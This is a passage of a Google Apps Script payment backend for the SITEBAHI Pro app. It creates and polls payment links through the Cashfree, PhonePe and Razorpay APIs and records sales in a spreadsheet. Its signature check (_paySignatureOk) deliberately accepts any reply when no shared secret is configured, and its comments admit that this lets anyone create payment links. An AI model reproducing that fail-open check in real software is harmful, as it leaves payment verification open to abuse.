  var ppSecret = (_prop('PHONEPE_CLIENT_SECRET') || '').trim();
  if (ppId && ppSecret) {
    return {
      provider: 'phonepe',
      api: 'v2',
      clientId: ppId,
      clientSecret: ppSecret,
      // 1 is what every live dashboard currently shows. Kept configurable because
      // it is the one PhonePe field that has changed value in the past.
      clientVersion: (_prop('PHONEPE_CLIENT_VERSION') || '1').trim(),
    };
  }

  var mid = (_prop('PHONEPE_MERCHANT_ID') || '').trim();
  var salt = (_prop('PHONEPE_SALT_KEY') || '').trim();
  if (mid && salt) {
    return {
      provider: 'phonepe',
      api: 'v1',
      merchantId: mid,
      saltKey: salt,
      saltIndex: (_prop('PHONEPE_SALT_INDEX') || '1').trim(),
    };
  }

  var id = (_prop('RAZORPAY_KEY_ID') || '').trim();
  var secret = (_prop('RAZORPAY_KEY_SECRET') || '').trim();
  // Both or neither. A key id with no secret cannot authenticate anything, and
  // answering 'no-gateway' sends the payer to the UPI path that does work.
  if (id && secret) return { provider: 'razorpay', id: id, secret: secret };
  return null;
}

/** See the note on attempt numbers in _payLink for what this decides. */
function _gwReusable(keys) {
  return keys.provider === 'razorpay' || keys.provider === 'cashfree';
}

function _gwCreateLink(keys, opts) {
  if (keys.provider === 'cashfree') return _cfCreate(keys, opts);
  if (keys.provider === 'phonepe') {
    return keys.api === 'v2' ? _pp2Create(keys, opts) : _pp1Create(keys, opts);
  }
  return _rzpCreate(keys, opts);
}

function _gwFindLink(keys, ref, tries) {
  if (keys.provider === 'cashfree') return _cfFind(keys, ref);
  if (keys.provider === 'phonepe') return _ppFind(keys, ref, tries);
  return _rzpFind(keys, ref);
}

// ---------------------------------------------------------------------------
// Cashfree — the Payment Links API. This is the account SITEBAHI runs on.
//
// WHY LINKS AND NOT ORDERS. Cashfree's Orders API hands back a
// `payment_session_id` that only its own checkout SDK can open, which would mean
// shipping that SDK in the app and keeping it current on three platforms. A
// payment link is a plain https page: the app opens it in the browser, the payer
// finishes on Cashfree's own domain, and the app learns the outcome by asking
// this script — the same shape the Razorpay path already had.
//
// TWO THINGS ARE DIFFERENT FROM RAZORPAY and both are handled here so that
// nothing above the seam has to know:
//
//   * Cashfree talks RUPEES. `link_amount` is 3999, not 399900, and
//     `link_amount_paid` comes back the same way. Everything above this line
//     counts in paise, so both are converted at the boundary — see _cfPaise.
//   * Cashfree makes `customer_phone` mandatory on a link, and this app's
//     checkout asks for a name and an email but not a phone. See _cfPhone: a
//     placeholder goes in the field, notifications are switched off so nothing is
//     ever sent to it, and the real name and email do go through.
// ---------------------------------------------------------------------------

/** The API base. Overridable, because a moved URL should be a paste, not an edit. */
function _cfBase() {
  var over = (_prop('CASHFREE_BASE') || '').trim();
  if (over) return over.replace(/\/+$/, '');
  var test = (_prop('CASHFREE_ENV') || 'live').trim().toLowerCase() === 'test';
  return test ? 'https://sandbox.cashfree.com/pg' : 'https://api.cashfree.com/pg';
}

/**
 * Cashfree authenticates on two headers rather than Basic auth, and pins the
 * request to a dated API version. The version is a property because Cashfree
 * retires old ones on notice: when that happens the fix is one paste.
 */
function _cfHeaders(keys) {
  return {
    'x-client-id': keys.id,
    'x-client-secret': keys.secret,
    'x-api-version': (_prop('CASHFREE_API_VERSION') || '2023-08-01').trim(),
  };
}

/** Where Cashfree sends the payer's browser afterwards. See the note on _doneScreen. */
function _cfReturn() {
  var self = ScriptApp.getService().getUrl() || '';
  return self ? self + '?action=done' : 'https://www.cashfree.com/';
}

/**
 * The link's own id, derived from the app's reference so it can be found again.
 *
 * Deterministic on purpose: Cashfree can hand a link back (_gwReusable), and the
 * only way to ask for it is by this id. Cashfree accepts letters, digits, `-` and
 * `_` up to 50 characters; the app's reference is a row id, so stripping to
 * letters and digits changes nothing about how unique it is.
 */
function _cfLinkId(ref) {
  return 'SB' + String(ref).replace(/[^A-Za-z0-9]/g, '').substring(0, 40);
}

/** Rupees, as Cashfree wants them, from paise. */
function _cfRupees(paise) {
  return Number((Number(paise || 0) / 100).toFixed(2));
}

/** Paise, as everything above the seam wants them, from Cashfree's rupees. */
function _cfPaise(rupees) {
  return Math.round(Number(rupees || 0) * 100);
}

/**
 * A phone number for a field Cashfree insists on and this app does not collect.
 *
 * The app's checkout asks for a name and an email because those go on the
 * receipt. It has never asked for a phone, and adding a mandatory one to get past
 * a validation rule would be a worse app. So: use what the app sent if it ever
 * starts sending one, otherwise a placeholder the owner can set.
 *
 * This is safe because the link is created with SMS, email and auto-reminders all
 * off, so Cashfree never sends anything to this number. It shows in the owner's
 * own dashboard beside the payer's real name and email, and nowhere else.
 */
function _cfPhone(opts) {
  var given = String((opts && opts.phone) || '').replace(/\D/g, '');
  if (given.length > 10) given = given.substring(given.length - 10);
  if (/^[6-9][0-9]{9}$/.test(given)) return given;
  var fallback = (_prop('CASHFREE_FALLBACK_PHONE') || '').replace(/\D/g, '');
  if (/^[6-9][0-9]{9}$/.test(fallback)) return fallback;
  return '9999999999';
}

/**
 * Creates the hosted page. Returns `{short_url, id}`, or `{error}`.
 *
 * No `link_expiry_time` is sent, for the same reason `_rzpCreate` sends no
 * `expire_by`: Cashfree refuses a second link carrying a `link_id` it has already
 * seen, and the link id IS derived from the app's payment row — so a link that
 * expired could never be replaced and the purchase would be stuck for good. A
 * link left open costs nothing and can be cancelled from the dashboard.
 */
function _cfCreate(keys, opts) {
  var payload = {
    link_id: _cfLinkId(opts.ref),
    link_amount: _cfRupees(opts.paise),
    link_currency: 'INR',
    link_purpose: 'SITEBAHI Pro - ' + opts.months + ' month' + (opts.months === 1 ? '' : 's'),
    customer_details: {
      customer_phone: _cfPhone(opts),
    },
    // No part payments. The status query treats anything short of PAID as unpaid,
    // and refusing the money outright is kinder than taking half and granting
    // nothing.
    link_partial_payments: false,
    // Off, and load-bearing: it is what makes the placeholder in _cfPhone safe.
    link_notify: { send_sms: false, send_email: false },
    link_auto_reminders: false,
    link_meta: { return_url: _cfReturn() },
    // Cashfree carries these back on the link and shows them in the dashboard.
    // Nothing here that the owner's own sheet does not already hold.
    link_notes: {
      account: String(opts.account || '').substring(0, 200),
      months: String(opts.months),
      coupon: String(opts.coupon || ''),
      ref: String(opts.ref || '').substring(0, 200),
    },
  };
  if (opts.name) payload.customer_details.customer_name = String(opts.name).substring(0, 100);
  if (opts.email) payload.customer_details.customer_email = String(opts.email).substring(0, 100);

  var res = UrlFetchApp.fetch(_cfBase() + '/links', {
    method: 'post',
    contentType: 'application/json',
    headers: _cfHeaders(keys),
    payload: JSON.stringify(payload),
    muteHttpExceptions: true, // so a 400 can be read and explained, not thrown
  });
  var body = {};
  try { body = JSON.parse(res.getContentText()) || {}; } catch (ignored) { body = {}; }

  if (res.getResponseCode() >= 300) {
    var why = _cfWhy(body, res.getResponseCode(), 'create');
    // The one failure with a specific cure: this reference already has a page.
    // Cashfree answers 409 for it, and says so in the message either way.
    if (res.getResponseCode() === 409 || /already exists|duplicate/i.test(why)) {
      return { error: 'ref-used', duplicate: true };
    }
    return { error: why };
  }
  if (!body.link_url) return { error: 'gateway-gave-no-page' };
  return { short_url: String(body.link_url), id: String(body.link_id || payload.link_id) };
}

/**
 * The link for one reference, flattened into this script's shape, or null.
 *
 * `link_status` is Cashfree's word and the mapping is argued here rather than at
 * the call site. PARTIALLY_PAID deliberately becomes `created`: the money is not
 * all there, so the purchase is not paid, and _payLink will happily hand the same
 * page back so the rest can be paid.
 *
 * The payment id costs a second request and is worth it. For Cashfree a refund is
 * raised against the ORDER id, not a payment id, so that is what goes in the
 * sheet — it is the number that ties a refund months later to this purchase.
 */
function _cfFind(keys, ref) {
  var linkId = _cfLinkId(ref);
  var res = UrlFetchApp.fetch(_cfBase() + '/links/' + encodeURIComponent(linkId), {
    method: 'get',
    headers: _cfHeaders(keys),
    muteHttpExceptions: true,
  });
  // 404 is the normal answer for "not created yet", not a fault.
  if (res.getResponseCode() >= 300) return null;
  var body;
  try { body = JSON.parse(res.getContentText()); } catch (ignored) { return null; }
  if (!body || !body.link_id) return null;

  var raw = String(body.link_status || '').toUpperCase();
  var status = raw === 'PAID' ? 'paid'
    : raw === 'CANCELLED' ? 'cancelled'
    : raw === 'EXPIRED' ? 'expired'
    : 'created';

  var out = {
    status: status,
    short_url: String(body.link_url || ''),
    id: String(body.link_id),
    amount_paid: _cfPaise(body.link_amount_paid),
    payments: [],
    attempt: 0,
  };
  if (status === 'paid') {
    var orderId = _cfPaidOrderId(keys, linkId);
    if (orderId) out.payments = [{ status: 'captured', payment_id: orderId }];
  }
  return out;
}

/** The id of the order that paid this link, or ''. */
function _cfPaidOrderId(keys, linkId) {
  var res = UrlFetchApp.fetch(
    _cfBase() + '/links/' + encodeURIComponent(linkId) + '/orders',
    { method: 'get', headers: _cfHeaders(keys), muteHttpExceptions: true },
  );
  if (res.getResponseCode() >= 300) return '';
  var list;
  try { list = JSON.parse(res.getContentText()); } catch (ignored) { return ''; }
  if (!list || !list.length) return '';
  for (var i = 0; i < list.length; i++) {
    var o = list[i] || {};
    if (String(o.order_status || '').toUpperCase() === 'PAID') {
      return String(o.order_id || o.cf_order_id || '');
    }
  }
  return '';
}

/**
 * A sentence about why Cashfree said no.
 *
 * As narrow as _ppWhy and for the same reason: `code`, `type` and `message` are
 * about the request and are safe, anything else in the body could be an echo of
 * the credentials, and this string ends up in a toast on a stranger's phone.
 */
function _cfWhy(body, httpCode, stage) {
  var b = body || {};
  var bits = [];
  if (b.code) bits.push(String(b.code));
  if (b.type && String(b.type) !== String(b.code)) bits.push(String(b.type));
  if (b.message && String(b.message) !== String(b.code)) bits.push(String(b.message));
  if (!bits.length) return 'gateway-' + stage + '-' + httpCode;
  return bits.join(': ').substring(0, 200);
}

// ---------------------------------------------------------------------------
// PhonePe
//
// THE ORDER ID PROBLEM, which is the only awkward part of this integration.
// PhonePe's merchantOrderId is limited to a few dozen characters and to
// [A-Za-z0-9_-]; the app's reference is forty hex characters. So the id sent to
// PhonePe is derived from the reference rather than being it:
//
//   SB + first 30 characters of the reference + T + attempt number
//
// Thirty hex characters is 120 bits, so two different purchases colliding is not
// a thing that happens. It is deterministic, which means this script can always
// work out what to ask about without storing a mapping — the attempt number is
// the only thing it has to remember, and that is what the sales sheet is for.
// ---------------------------------------------------------------------------

/** Deterministic, ≤35 characters, and unique per attempt. */
function _ppOrderId(ref, attempt) {
  var stem = String(ref).replace(/[^A-Za-z0-9]/g, '').substring(0, 30);
  return 'SB' + stem + 'T' + (Number(attempt) || 1);
}

/**
 * A PhonePe host, from properties, with a default.
 *
 * Every URL is overridable on purpose. PhonePe has moved these hosts before, and
 * an owner whose sales stop because of it should be able to fix them by pasting a
 * new value into Script Properties — not by waiting for a new copy of this file.
 */
function _ppHost(kind) {
  var test = (_prop('PHONEPE_ENV') || 'live').trim().toLowerCase() === 'test';
  var over = (_prop('PHONEPE_' + kind + '_BASE') || '').trim();
  if (over) return over.replace(/\/+$/, '');
  var live = {
    OAUTH: 'https://api.phonepe.com/apis/identity-manager',
    PG: 'https://api.phonepe.com/apis/pg',
    HERMES: 'https://api.phonepe.com/apis/hermes',
  };
  var sandbox = {
    OAUTH: 'https://api-preprod.phonepe.com/apis/pg-sandbox',
    PG: 'https://api-preprod.phonepe.com/apis/pg-sandbox',
    HERMES: 'https://api-preprod.phonepe.com/apis/pg-sandbox',
  };
  return (test ? sandbox : live)[kind];
}

/** Where PhonePe sends the payer's browser when they are finished. */
function _ppRedirect() {
  var self = ScriptApp.getService().getUrl() || '';
  return self ? self + '?action=done' : 'https://phonepe.com/';
}

/**
 * An OAuth access token for the v2 API, cached.
 *
 * The caching is not an optimisation, it is a quota decision. The app polls the
 * status endpoint every four seconds for up to ten minutes, which is 150 calls
 * per purchase; fetching a token for each of them would spend a whole day's
 * UrlFetchApp allowance on a handful of sales. One token covers all of them.
 *
 * Returns {token} or {error}.
 */
function _pp2Token(keys) {
  var cache = CacheService.getScriptCache();
  var key = 'pp2tok:' + keys.clientId + ':' + keys.clientVersion;
  var hit = cache.get(key);
  if (hit) return { token: hit };

  var res = UrlFetchApp.fetch(_ppHost('OAUTH') + '/v1/oauth/token', {
    method: 'post',
    // Form-encoded, not JSON. Passing `payload` as an object is what makes
    // UrlFetchApp send application/x-www-form-urlencoded, which this endpoint —
    // unlike every other one here — requires.
    payload: {
      client_id: keys.clientId,
      client_version: keys.clientVersion,
      client_secret: keys.clientSecret,
      grant_type: 'client_credentials',
    },
    muteHttpExceptions: true,
  });
  var body = {};
  try { body = JSON.parse(res.getContentText()) || {}; } catch (ignored) { body = {}; }
  if (res.getResponseCode() >= 300 || !body.access_token) {
    return { error: _ppWhy(body, res.getResponseCode(), 'auth') };
  }

  // expires_at is seconds since the epoch. Sixty seconds of margin so a token
  // cannot expire between being read from the cache and being used, and six
  // hours is the longest Apps Script will hold anything.
  var life = Math.floor(Number(body.expires_at || 0) - (Date.now() / 1000) - 60);
  if (!(life > 0)) life = 1800;
  cache.put(key, String(body.access_token), Math.min(life, 21600));
  return { token: String(body.access_token) };
}

/** Creates a v2 checkout order. Returns {short_url, id} or {error}. */
function _pp2Create(keys, opts) {
  var auth = _pp2Token(keys);
  if (auth.error) return { error: auth.error };

  var orderId = _ppOrderId(opts.ref, opts.attempt);
  var res = UrlFetchApp.fetch(_ppHost('PG') + '/checkout/v2/pay', {
    method: 'post',
    contentType: 'application/json',
    headers: { Authorization: 'O-Bearer ' + auth.token },
    payload: JSON.stringify({
      merchantOrderId: orderId,
      amount: opts.paise,
      // Twenty minutes. Long enough for anybody to finish paying, short enough
      // that a page abandoned in favour of a second attempt dies quickly — see
      // the note on attempt numbers in _payLink.
      expireAfter: 1200,
      // udf fields are the only place PhonePe will carry the merchant's own
      // context. Nothing identifying goes in beyond what the owner's own sheet
      // already holds, and no email address: these are echoed back in webhooks
      // and dashboards the owner is not the only reader of.
      metaInfo: {
        udf1: String(opts.months || ''),
        udf2: String(opts.account || '').substring(0, 60),
        udf3: String(opts.coupon || ''),
        udf4: String(opts.ref || '').substring(0, 60),
      },
      paymentFlow: {
        type: 'PG_CHECKOUT',
        message: 'SITEBAHI Pro — ' + opts.months + ' month' + (opts.months === 1 ? '' : 's'),
        merchantUrls: { redirectUrl: _ppRedirect() },
      },
    }),
    muteHttpExceptions: true,
  });
  var body = {};
  try { body = JSON.parse(res.getContentText()) || {}; } catch (ignored) { body = {}; }

  if (res.getResponseCode() >= 300) {
    var why = _ppWhy(body, res.getResponseCode(), 'create');
    if (/duplicate|already|exists/i.test(why)) return { error: 'ref-used', duplicate: true };
    return { error: why };
  }
  var url = String(body.redirectUrl || '');
  if (!url) return { error: 'gateway-gave-no-page' };
  return { short_url: url, id: orderId };
}

/**
 * Asks about one purchase, newest attempt first, and stops at the first one that
 * was paid.
 *
 * Newest first because that is the page the payer is looking at, so it is the
 * answer that matters in the common case and the loop usually ends immediately.
 * It still looks back over the previous two, because a payer who tapped "Open
 * again" and then went back and paid the older page has genuinely paid — and a
 * purchase that shows as unpaid after the money left somebody's account is the
 * one failure this whole file exists to prevent.
 */
function _ppFind(keys, ref, tries) {
  var top = Math.max(Number(tries) || 0, 1);
  var floor = Math.max(1, top - 2);
  var newest = null;
  for (var n = top; n >= floor; n--) {
    var one = keys.api === 'v2'
      ? _pp2Status(keys, _ppOrderId(ref, n))
      : _pp1Status(keys, _ppOrderId(ref, n));
    if (!one) continue;
    one.attempt = n;
    if (one.status === 'paid') return one;
    if (!newest) newest = one;
  }
  return newest;
}

/** One v2 order, in this script's shape, or null. */
function _pp2Status(keys, orderId) {
  var auth = _pp2Token(keys);
  if (auth.error) return null;
  var res = UrlFetchApp.fetch(
    _ppHost('PG') + '/checkout/v2/order/' + encodeURIComponent(orderId) + '/status?details=true',
    {
      method: 'get',
      headers: { Authorization: 'O-Bearer ' + auth.token },
      muteHttpExceptions: true,
    });
  // 404 is the normal answer for an attempt number that was written to the sheet
  // and then never created, so it is a "nothing here", not an error.
  if (res.getResponseCode() >= 300) return null;
  var body;
  try { body = JSON.parse(res.getContentText()); } catch (ignored) { return null; }
  if (!body) return null;
  return _ppShape(String(body.state || ''), body.amount, _pp2PaymentId(body), orderId);
}

/**
 * PhonePe's word for what happened, flattened to this script's four.
 *
 * COMPLETED is the only one that means money in the account. PENDING covers both
 * "not started" and "in flight at a bank", and both have to keep the app waiting.
 * FAILED is mapped to `expired` rather than `cancelled` for one practical reason:
 * the app treats cancelled as "the payer walked away" and stops, while a failed
 * card or a declined UPI mandate is somebody who is still standing there wanting
 * to buy, and should be offered the page again.
 */
function _ppShape(state, amount, payId, orderId) {
  var s = String(state || '').toUpperCase();
  var status = s === 'COMPLETED' ? 'paid'
    : s === 'FAILED' ? 'expired'
    : 'created';
  return {
    status: status,
    short_url: '',
    id: orderId,
    amount_paid: status === 'paid' ? Number(amount || 0) : 0,
    payments: payId ? [{ status: 'captured', payment_id: payId }] : [],
  };
}

/** The bank/UPI transaction id inside a v2 status reply, or ''. */
function _pp2PaymentId(body) {
  var list = body.paymentDetails || [];
  for (var i = 0; i < list.length; i++) {
    var p = list[i] || {};
    if (String(p.state || '').toUpperCase() === 'COMPLETED') {
      return String(p.transactionId || p.paymentId || '');
    }
  }
  return list.length && list[0] ? String(list[0].transactionId || list[0].paymentId || '') : '';
}

/**
 * The older salt-key API. Same two questions, a different way of proving who is
 * asking: a SHA-256 over the request and the salt, rather than a bearer token.
 */
function _pp1Create(keys, opts) {
  var orderId = _ppOrderId(opts.ref, opts.attempt);
  var payload = {
    merchantId: keys.merchantId,
    merchantTransactionId: orderId,
    // The account id, not the email address: this value appears in the merchant's
    // dashboard and in PhonePe's own records, and it does not need to be a person.
    merchantUserId: String(opts.account || 'sitebahi').substring(0, 36),
    amount: opts.paise,
    redirectUrl: _ppRedirect(),
    redirectMode: 'REDIRECT',
    paymentInstrument: { type: 'PAY_PAGE' },
  };
  if (/^[6-9]\d{9}$/.test(String(opts.phone || ''))) payload.mobileNumber = String(opts.phone);

  var encoded = Utilities.base64Encode(JSON.stringify(payload));
  var res = UrlFetchApp.fetch(_ppHost('HERMES') + '/pg/v1/pay', {
    method: 'post',
    contentType: 'application/json',
    headers: { 'X-VERIFY': _pp1Verify(keys, encoded + '/pg/v1/pay') },
    payload: JSON.stringify({ request: encoded }),
    muteHttpExceptions: true,
  });
  var body = {};
  try { body = JSON.parse(res.getContentText()) || {}; } catch (ignored) { body = {}; }

  if (res.getResponseCode() >= 300 || body.success === false) {
    var why = _ppWhy(body, res.getResponseCode(), 'create');
    if (/duplicate|already|exists/i.test(why)) return { error: 'ref-used', duplicate: true };
    return { error: why };
  }
  var info = ((body.data || {}).instrumentResponse || {}).redirectInfo || {};
  var url = String(info.url || '');
  if (!url) return { error: 'gateway-gave-no-page' };
  return { short_url: url, id: orderId };
}

function _pp1Status(keys, orderId) {
  var path = '/pg/v1/status/' + keys.merchantId + '/' + orderId;
  var res = UrlFetchApp.fetch(_ppHost('HERMES') + path, {
    method: 'get',
    headers: {
      'X-VERIFY': _pp1Verify(keys, path),
      'X-MERCHANT-ID': keys.merchantId,
    },
    muteHttpExceptions: true,
  });
  if (res.getResponseCode() >= 300) return null;
  var body;
  try { body = JSON.parse(res.getContentText()); } catch (ignored) { return null; }
  if (!body || body.success === false) return null;
  var data = body.data || {};
  return _ppShape(String(data.state || ''), data.amount, String(data.transactionId || ''), orderId);
}

/** sha256(message + saltKey) + '###' + saltIndex, which is all X-VERIFY is. */
function _pp1Verify(keys, message) {
  var bytes = Utilities.computeDigest(
    Utilities.DigestAlgorithm.SHA_256, message + keys.saltKey, Utilities.Charset.UTF_8);
  var hex = bytes.map(function (b) {
    return ('0' + (b & 0xff).toString(16)).slice(-2);
  }).join('');
  return hex + '###' + keys.saltIndex;
}

/**
 * A sentence about why PhonePe said no.
 *
 * Deliberately narrow about what it passes on. `code` and `message` are safe —
 * they are about the request. Anything else in the body could be an echo of the
 * credentials, and this string ends up in the app's error toast on a stranger's
 * phone.
 */
function _ppWhy(body, httpCode, stage) {
  var b = body || {};
  var bits = [];
  if (b.code) bits.push(String(b.code));
  if (b.message && String(b.message) !== String(b.code)) bits.push(String(b.message));
  if (!bits.length && b.error) bits.push(String(b.error));
  if (!bits.length) return 'gateway-' + stage + '-' + httpCode;
  return bits.join(': ').substring(0, 200);
}

// ---------------------------------------------------------------------------
// Razorpay — the Payment Links API, kept so an account already set up on it
// keeps working without the owner touching anything.
// ---------------------------------------------------------------------------

/** Basic auth, the only authentication Razorpay's REST API takes. */
function _gwAuth(keys) {
  return 'Basic ' + Utilities.base64Encode(keys.id + ':' + keys.secret);
}

/**
 * Creates the hosted page. Returns `{short_url, id}`, or `{error}`.
 *
 * No `expire_by` is sent, on purpose. Razorpay refuses a second link carrying a
 * reference_id it has already seen, and the reference IS the app's payment row —
 * so a link that expires can never be replaced, and the purchase would be stuck
 * for good. A link that stays open costs nothing and can be cancelled from the
 * dashboard.
 */
function _rzpCreate(keys, opts) {
  var payload = {
    amount: opts.paise,
    currency: 'INR',
    // No part payments. The status query treats `partially_paid` as unpaid, and
    // refusing the money outright is kinder than taking half and granting nothing.
    accept_partial: false,
    reference_id: opts.ref,
    description: 'SITEBAHI Pro — ' + opts.months + ' month' + (opts.months === 1 ? '' : 's'),
    notify: { sms: false, email: false },
    reminder_enable: false,
    notes: {
      account: opts.account || '',
      months: String(opts.months),
      coupon: opts.coupon || '',
    },
  };
  var customer = {};
  if (opts.name) customer.name = opts.name;
  if (opts.email) customer.email = opts.email;
  if (customer.name || customer.email) payload.customer = customer;

  var res = UrlFetchApp.fetch('https://api.razorpay.com/v1/payment_links', {
    method: 'post',
    contentType: 'application/json',
    headers: { Authorization: _gwAuth(keys) },
    payload: JSON.stringify(payload),
    muteHttpExceptions: true, // so a 400 can be read and explained, not thrown
  });
  var body = {};
  try { body = JSON.parse(res.getContentText()) || {}; } catch (ignored) { body = {}; }

  if (res.getResponseCode() >= 300) {
    var why = (body.error && body.error.description) || ('gateway-' + res.getResponseCode());
    // The one failure with a specific cure: this reference already has a page.
    if (/already exists/i.test(why)) return { error: 'ref-used', duplicate: true };
    return { error: why };
  }
  if (!body.short_url) return { error: 'gateway-gave-no-page' };
  return { short_url: String(body.short_url), id: String(body.id || '') };
}

/**
 * The link for one reference, or null. Newest wins, because a cancelled older
 * attempt must not mask a live one.
 *
 * On a paid link the payment ids are fetched separately: the list endpoint does
 * not always carry them, and the payment id is what ties a refund request to a
 * purchase months later.
 */
function _rzpFind(keys, ref) {
  var url = 'https://api.razorpay.com/v1/payment_links?reference_id=' + encodeURIComponent(ref);
  var res = UrlFetchApp.fetch(url, {
    method: 'get',
    headers: { Authorization: _gwAuth(keys) },
    muteHttpExceptions: true,
  });
  if (res.getResponseCode() >= 300) return null;
  var body;
  try { body = JSON.parse(res.getContentText()); } catch (ignored) { return null; }
  var list = (body && body.payment_links) || [];
  if (!list.length) return null;

  var best = list[0];
  for (var i = 1; i < list.length; i++) {
    if (Number(list[i].created_at || 0) >= Number(best.created_at || 0)) best = list[i];
  }
  if (best.status === 'paid' && !(best.payments && best.payments.length) && best.id) {
    var full = _rzpOneLink(keys, best.id);
    if (full) return full;
  }
  return best;
}

/** One link by its own id, which is the response that carries `payments`. */
function _rzpOneLink(keys, id) {
  var res = UrlFetchApp.fetch('https://api.razorpay.com/v1/payment_links/' + encodeURIComponent(id), {
    method: 'get',
    headers: { Authorization: _gwAuth(keys) },
    muteHttpExceptions: true,
  });
  if (res.getResponseCode() >= 300) return null;
  try { return JSON.parse(res.getContentText()); } catch (ignored) { return null; }
}

// ---------------------------------------------------------------------------
// signing, for money
// ---------------------------------------------------------------------------

/**
 * HMAC-SHA256 over 'pay-v1|' + message, hex — matching PayGateway.paySignature
 * in lib/services/pay_gateway.dart. Returns '' when no secret is set.
 *
 * `pay-v1` is not tidiness. One secret signs four different things in this app
 * (activation codes, coupon tags, event uploads and this), and without a prefix
 * per purpose a signature captured from one could be replayed as another — an
 * event upload's signature becoming a valid "this reference is paid".
 */
function _paySign(message) {
  var secret = _prop('SHARED_SECRET') || '';
  if (!secret) return '';
  var bytes = Utilities.computeHmacSha256Signature('pay-v1|' + message, secret);
  return bytes.map(function (b) {
    return ('0' + (b & 0xff).toString(16)).slice(-2);
  }).join('');
}

/**
 * Whether [sig] is a real signature over [message].
 *
 * With no SHARED_SECRET set this returns true, exactly as the event check does:
 * an owner part-way through setup gets a working sheet rather than a wall of
 * refusals. It is worth being explicit about what that costs — a script in that
 * state will create payment links for anyone who finds the URL. They pay the
 * owner's Razorpay account and the app then refuses to activate from the unsigned
 * reply, so the money is real and the Pro is not. Setting the secret is what makes
 * automatic activation work at all, which is the incentive pointing the right way.
 */
function _paySignatureOk(message, sig) {
  var secret = _prop('SHARED_SECRET') || '';
  if (!secret) return true;
  if (!sig) return false;
  return _equal(_paySign(message), String(sig).toLowerCase());
}

// ---------------------------------------------------------------------------
// the sales tab
//
// A second sheet, one row per purchase, so the owner has the money in one place
// without reading it out of the event stream. The events tab stays the append-only
// record of what devices said; this one is the ledger of what was charged.
// ---------------------------------------------------------------------------

var SALE_COLUMNS = [
  'ref',        // the app's payments row id — the join to everything else
  'created',    // when the link was made
  'paid',       // when the money landed, blank until then
  'status',     // created | paid
  'paise',
  'rupees',
  'months',
  'name',
  'email',
  'account',
  'coupon',
  'percent',
  'linkId',     // plink_... or the PhonePe merchantOrderId
  'paymentId',  // pay_... / the UPI transaction id — this is what a refund needs
  // Added after the first version. New columns go at the END, always: the header
  // row is the column order, and inserting one would silently move every value in
  // every row a sheet already holds.
  'attempt',    // how many checkout pages this purchase has been given. Razorpay
                // never needs more than one; PhonePe cannot re-issue a page, so
                // "Open again" mints another — see the note in _payLink.
  'dupPaid',    // set only in the case worth a refund: a second attempt was also
                // paid. Blank on every normal sale, so a filter on this column is
                // the owner's whole reconciliation job.
];

function _salesSheet() {
  var ss = SpreadsheetApp.getActiveSpreadsheet();
  var sheet = ss.getSheetByName(SALES_SHEET);
  if (!sheet) sheet = ss.insertSheet(SALES_SHEET);
  if (sheet.getLastRow() === 0) {
    sheet.appendRow(SALE_COLUMNS);
    sheet.setFrozenRows(1);
    return sheet;
  }
  // A tab made by an earlier version of this script has a shorter header, and the
  // code below addresses columns by name — so a missing name would write into
  // whatever happened to be at that index. Widening the header is enough, because
  // new columns are only ever added at the end: the old rows keep their values and
  // simply have nothing under the new headings.
  var width = sheet.getLastColumn();
  if (width < SALE_COLUMNS.length) {
    sheet.getRange(1, width + 1, 1, SALE_COLUMNS.length - width)
      .setValues([SALE_COLUMNS.slice(width)]);
  }
  return sheet;
}

/**
 * How many checkout pages this purchase has already been given, or 0.
 *
 * Read on every status poll, so it is cached for a minute. The number only ever
 * goes up, and it changes when a payer taps "Open again" — a minute of staleness
 * costs at most one poll looking at the previous attempt, which _ppFind does
 * anyway.
 */
function _saleAttempt(ref) {
  var cache = CacheService.getScriptCache();
  var key = 'att:' + ref;
  var hit = cache.get(key);
  if (hit !== null && hit !== undefined && hit !== '') return Number(hit);
  var n = 0;
  try {
    var sheet = _salesSheet();
    var row = _saleRow(sheet, ref);
    if (row) n = Number(sheet.getRange(row, SALE_COLUMNS.indexOf('attempt') + 1).getValue()) || 1;
  } catch (err) {
    // A sheet that cannot be read must not stop a sale. Zero means "make the
    // first page", which is the safe guess: at worst a payer gets a fresh page.
    n = 0;
  }
  cache.put(key, String(n), 60);
  return n;
}

/**
 * Writes, or updates, the "a page was made for this" row.
 *
 * Swallows its own failures, and that is the important part: for Razorpay the
 * payment page has already been created when this runs, and throwing here would
 * answer the payer "the page could not be made" about a page that exists and that
 * they may then pay on twice. A missing row is a bookkeeping problem; a lost link
 * is a lost sale.
 *
 * Called twice per PhonePe attempt — once before the create, to reserve the
 * attempt number the order id is derived from, and once after, to record the id
 * that came back. The second call must therefore UPDATE rather than skip, which is
 * why an existing row is no longer simply left alone.
 */
function _logSale(ref, linkId, priced, req, attempt) {
  var n = Number(attempt) || 1;
  try {
    var lock = LockService.getScriptLock();
    lock.waitLock(20000);
    try {
      var sheet = _salesSheet();
      var row = _saleRow(sheet, ref);
      if (row) {
        // A re-used Razorpay link is not a second sale, and nothing here changes.
        // A fresh PhonePe attempt is the same sale on a new page: the attempt
        // number and the id move, the money columns and `created` do not.
        var atCol = SALE_COLUMNS.indexOf('attempt') + 1;
        if (n > (Number(sheet.getRange(row, atCol).getValue()) || 0)) {
          sheet.getRange(row, atCol).setValue(n);
        }
        if (linkId) sheet.getRange(row, SALE_COLUMNS.indexOf('linkId') + 1).setValue(_cell(linkId));
        // The cached count would otherwise hand the next poll the old number and
        // send it looking at the wrong order id.
        CacheService.getScriptCache().put('att:' + ref, String(n), 60);
        return;
      }
      sheet.appendRow(SALE_COLUMNS.map(function (c) {
        switch (c) {
          case 'ref': return ref;
          case 'created': return new Date();
          case 'status': return 'created';
          case 'paise': return priced.paise;
          case 'rupees': return priced.paise / 100;
          case 'months': return Number(req.months) || '';
          // Same guard as the events sheet, for the same reason: these three come
          // out of the payment request, which a patched app writes freely. See _cell.
          case 'name': return _cell(req.name);
          case 'email': return _cell(req.email);
          case 'account': return _cell(req.account);
          case 'coupon': return priced.percent ? _cell(req.coupon) : '';
          case 'percent': return priced.percent || '';
          case 'linkId': return linkId || '';
          case 'attempt': return n;
          default: return '';
        }
      }));
      CacheService.getScriptCache().put('att:' + ref, String(n), 60);
    } finally {
      lock.releaseLock();
    }
  } catch (err) {
    // Deliberately silent. See above.
  }
}

/**
 * Marks a reference paid. Idempotent — the app polls every four seconds and asks
 * again every time it comes back to the foreground, so this runs many times for
 * one sale and must only ever change the row once.
 *
 * The one thing it does NOT treat as a repeat is a different attempt number being
 * paid. That means the payer had two pages open and paid both, and the owner is
 * holding money for one purchase twice: it goes in the `dupPaid` column, because
